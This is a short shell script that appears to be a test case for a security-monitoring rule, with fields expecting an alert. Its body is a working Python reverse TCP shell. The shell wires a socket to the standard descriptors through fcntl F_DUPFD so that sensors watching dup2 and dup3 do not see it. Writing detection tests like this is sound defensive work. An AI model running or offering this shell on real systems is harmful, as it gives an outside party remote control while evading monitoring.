#!/bin/sh
# @file python-fcntl-dupfd.sh
# @brief Python puts the connection on its standard descriptors with fcntl and F_DUPFD, never calling dup2 or dup3, and becomes sh.
# @author Santiago Caicedo
#
# source: a way around sensors that watch dup2 and dup3, applied to the python shell
# mode: reverse-tcp
# needs: python3
# expect: alert
# rule: R1
# severity: critical

exec python3 -c 'import fcntl,os,socket,sys
s=socket.socket();s.connect((sys.argv[1],int(sys.argv[2])))
for fd in (0,1,2):
    os.close(fd)
    fcntl.fcntl(s.fileno(),fcntl.F_DUPFD,fd)
os.execl("/bin/sh","sh","-i")' "$1" "$2"
